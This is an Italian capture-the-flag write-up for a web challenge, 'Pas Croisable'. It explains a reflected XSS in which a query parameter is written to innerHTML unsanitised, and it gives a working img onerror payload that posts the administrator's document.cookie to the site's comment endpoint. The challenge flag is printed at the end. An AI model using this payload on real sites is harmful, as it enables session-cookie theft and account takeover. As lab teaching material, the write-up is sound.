# Pas Croisable

**Competizione:** StarHackademINT 2026 <br>
**Categoria:** Web

<img src="challenge.png">

---

## Soluzione

<img src="home.png">

La challenge ci chiede di recuperare il cookie dell'amministratore inviandogli un messaggio.

Analizzando il JavaScript della pagina, trovo il seguente codice:

```js
const Input = document.getElementById("input");
const Display = document.getElementById("display");
const Input_comm = document.getElementById("input-commentaire");

const params = new URLSearchParams(window.location.search);
const message = params.get('message') || 'Message Personalisé';

Input.value = message
Display.innerHTML = Input.value;

Input.onkeyup = (event) => {
    if (event.key === "Enter" && document.activeElement === Input) {
        window.history.replaceState(null, "", `/?message=${event.target.value}`);
        window.location.reload();
    }
};

Input_comm.onkeyup = (event) => {
    if (event.key === "Enter" && document.activeElement === Input_comm) {
        fetch("/api/comment/", {method: "POST", body: JSON.stringify({message: Input_comm.value,}), headers: {"Content-type": "application/json; charset=UTF-8"}}).then(r => {
        const Status = document.getElementById("status-commentaire");
        if (r.ok) {
        let f = document.createElement("div")
        f.innerText = Input_comm.value
        document.getElementById("status-commentaire").appendChild(f)
        } else {
        Status.textContent = "Il y a eu un problème. Contactez un administrateur.";
        Status.className = "error";
    }
    })
    }
};

async function send() {
    const Status = document.getElementById("status");
    const response = await fetch("/api/visit", {method: "POST", headers: {"Content-Type": "application/json"}, body: JSON.stringify({ message: Input.value })});
    if (response.ok) {
        Status.textContent = "Le message a bien été reçu. Il sera lu sous peu.";
        Status.className = "success";
    } else {
        Status.textContent = "Il y a eu un problème. Contactez un administrateur.";
        Status.className = "error";
    }
}
```

Il pezzo che ci interessa è questo:

```js
Input.value = message
Display.innerHTML = Input.value;
```

Il valore di `message` viene prelevato direttamente dal parametro `message` della query string e successivamente assegnato a **innerHTML** senza alcuna **sanitizzazione**.

Un classico **XSS** perché un valore controllato dall'attaccante viene interpretato come HTML dal browser.

Premendo `Enter` nel campo dei commenti posso inoltre osservare che il messaggio viene inviato a:

```js
fetch("/api/comment/", {
    method: "POST",
    body: JSON.stringify({
        message: Input_comm.value
    }),
    headers: {
        "Content-type": "application/json; charset=UTF-8"
    }
})
```

e, in caso di successo, il commento viene visualizzato nella pagina:

<img src="commentaires.png">

Questo comportamento non è fondamentale per sfruttare la XSS tuttavia ci permette di individuare l'endpoint **/api/comment/**

Posso sfruttare il fatto che il browser dell'amministratore può effettuare richieste verso lo stesso dominio del sito.

Basta far eseguire JavaScript al browser dell'amministratore e utilizzare quell'endpoint per pubblicare il valore di `document.cookie` come nuovo commento.

Inserisco nel campo `message` il seguente payload:

```html
<img src=x onerror="fetch('/api/comment/',{method:'POST',headers:{'Content-type':'application/json'},body:JSON.stringify({message:document.cookie})})">
```

Premendo **Envoyer le message**, il payload viene inviato a **/api/visit**. Quando l'amministratore apre il messaggio,  `Display.innerHTML = Input.value` interpreta il payload come HTML, eseguendo  `onerror` e inviando `document.cookie ` a **/api/comment/**.

Ricaricando la pagina, il cookie dell'amministratore è quindi visibile tra i commenti e contiene la flag:

<img src="flag.png">

---

## Flag

```
Star{Scr1pting_4cr055_W3b51t35}
```